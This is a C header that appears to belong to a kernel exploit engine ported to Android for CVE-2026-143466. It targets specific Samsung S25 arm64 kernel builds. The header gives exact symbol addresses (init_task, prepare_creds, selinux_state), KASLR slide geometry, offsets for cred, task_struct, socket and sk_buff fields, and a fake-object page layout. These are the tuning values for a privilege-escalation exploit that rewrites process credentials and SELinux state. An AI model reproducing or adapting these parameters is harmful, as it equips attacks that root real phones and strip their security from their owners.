#ifndef CVE_2026_143466_KERNEL_PARAMS_H
#define CVE_2026_143466_KERNEL_PARAMS_H

/*
 * CVE-2026-143466 Android port - target kernel parameters.
 *
 * ARM64 (AArch64) ONLY.  The engine #errors on any other architecture.
 *
 * Values come from the exact target vmlinux and BTF.  All four December S25
 * builds share these layouts and key symbols.  Link-time addresses do not
 * include the KASLR slide; the engine adds the leaked slide.
 */

#define KP_KERNEL_RELEASE "6.6.127-android15-8-p51d15ae-abogkiS938USQSEDZL3-4k"
#define KP_KERNEL_BUILD   "S938U1UESEDZL3"

/* Link-time kernel symbol addresses. */
#define KP_SOCK_RFREE_JT              0xffffffc080e6f2d4ULL
#define KP_SOCK_WFREE_JT              0xffffffc080e6efd0ULL
#define KP_SELINUX_STATE              0xffffffc0825a0810ULL
#define KP_PERCPU_TCP_FW_ALLOC        0xffffffc08230e990ULL
#define KP_INIT_TASK                  0xffffffc08234e2c0ULL
#define KP_PREPARE_CREDS              0xffffffc0800e49a8ULL
#define KP_CTL_ENTRY                  0xffffffc08235f770ULL
#define KP_CTL_DATA                   0xffffffc082559328ULL

/* Legacy oops/read path only; non-zero to pass the shared startup guard. */
#define KP_ANCHOR_M_NEXT_CJT          0xffffffc0801812dcULL
#define KP_ANCHOR_CS_START_CJT        0xffffffc080c9b494ULL
#define KP_ANCHOR_BIT_WAIT_E80        0xffffffc081160e48ULL
#define KP_ANCHOR_SHOW_MAP_CJT        0xffffffc0804799c0ULL
#define KP_ANCHOR_SHOW_SMAP_CJT       0xffffffc080479f60ULL
#define KP_ANCHOR_SELINUX_SK_FREE_CJT 0xffffffc0807076f4ULL
#define KP_ANCHOR_MOUNT_LOCK          0xffffffc082339600ULL
#define KP_ANCHOR_RENAME_LOCK4        0xffffffc082339580ULL

/* KASLR / address-space geometry.  The arm64 text base is only 64 KiB
 * aligned, and the runtime slide includes the physical placement modulo
 * 2 MiB, so it can be sub-2 MiB (for example 0x180000). */
#define KP_KASLR_ALIGN                0x10000ULL
#define KP_KASLR_MAX_SLIDE            0x3000000000ULL
#define KP_DIRECT_MAP_BASE            0xffffff8000000000ULL
#define KP_PAGE_OFFSET                0xffffff8000000000ULL
#define KP_BASE_MASK                  0x7fffULL
#define KP_SKB_BAD_HEAD               0xdead000000000000ULL

/* Trace event IDs and PFN-oracle / reclaim geometry. */
#define KP_EVENT_INET_SOCK_SET_STATE  1141U
#define KP_EVENT_KMEM_CACHE_ALLOC     269U
#define KP_EVENT_MM_PAGE_ALLOC        275U
#define KP_MEMSTART_ALIGN             0x40000000ULL
#define KP_UDS_ORDER                  3U
#define KP_UDS_GFP                    0x5428c0U
#define KP_UDS_HEADER_LEN             16000ULL
#define KP_TCPV6_REQ_BYTES            2536ULL
#define KP_PREPARE_CREDS_CALLSITE_OFF 0x20ULL
#define KP_CRED_REQ_BYTES             184ULL

/* task_struct / cred field offsets. */
#define KP_OFF_TASK_TASKS         1360U
#define KP_OFF_TASK_TASKS_PREV    1368U
#define KP_OFF_TASK_CRED          2080U

#define KP_OFF_CRED_UID           8U
#define KP_OFF_CRED_GID           12U
#define KP_OFF_CRED_EUID          24U
#define KP_OFF_CRED_EGID          28U
#define KP_OFF_CRED_FSUID         32U
#define KP_OFF_CRED_FSGID         36U
#define KP_OFF_CRED_CAP_PRM       56U
#define KP_OFF_CRED_CAP_EFF       64U

#define KP_OFF_CTL_DATA           8U
#define KP_OFF_CTL_DATA_HI        4U

/* socket / proto / sk_buff field offsets. */
#define KP_OFF_SOCK_RMEM_ALLOC        240U
#define KP_OFF_SOCK_SK_PROT           40U
#define KP_OFF_SOCK_SK_FORWARD_ALLOC  264U
#define KP_OFF_SOCK_SK_WMEM_ALLOC     340U
#define KP_OFF_PROTO_MEMORY_ALLOCATED 256U
#define KP_OFF_PROTO_PER_CPU_FW_ALLOC 264U

#define KP_OFF_SKB_SK                 24U
#define KP_OFF_SKB_DESTRUCTOR         96U
#define KP_OFF_SKB_TRUESIZE           224U
#define KP_OFF_SKB_USERS              228U
#define KP_OFF_SKB_HEAD               208U
#define KP_OFF_SKB_END                204U
#define KP_OFF_SKB_CLONED             126U
#define KP_OFF_SKB_ACTIVE_EXTENSIONS  127U
#define KP_OFF_SKB_FCLONE_REF         480U
#define KP_OFF_SKB_SHINFO_DATAREF     32U

/* ipv6_pinfo field offsets. */
#define KP_OFF_IPV6_PINFO_ACL         96U
#define KP_OFF_IPV6_PINFO_OPT         112U
#define KP_OFF_IPV6_PINFO_PKTOPTIONS  120U
#define KP_OFF_IPV6_PINFO_RXPMTU      128U

/* TCPv6 slab geometry and fake-object page layout. */
#define KP_TCPV6_OBJECT_BYTES         2560ULL
#define KP_TCPV6_OBJECTS_PER_SLAB     12U
#define KP_OFF_TCP6_PINFO             2384U

#define KP_OFF_FAKE_SKB               0x40ULL
#define KP_OFF_FAKE_SHINFO            0x280ULL
#define KP_OFF_FAKE_SOCK              0x400ULL
#define KP_OFF_FAKE_PROTO             0x600ULL
#define KP_OFF_FAKE_DUMMY             0x800ULL

#endif /* CVE_2026_143466_KERNEL_PARAMS_H */
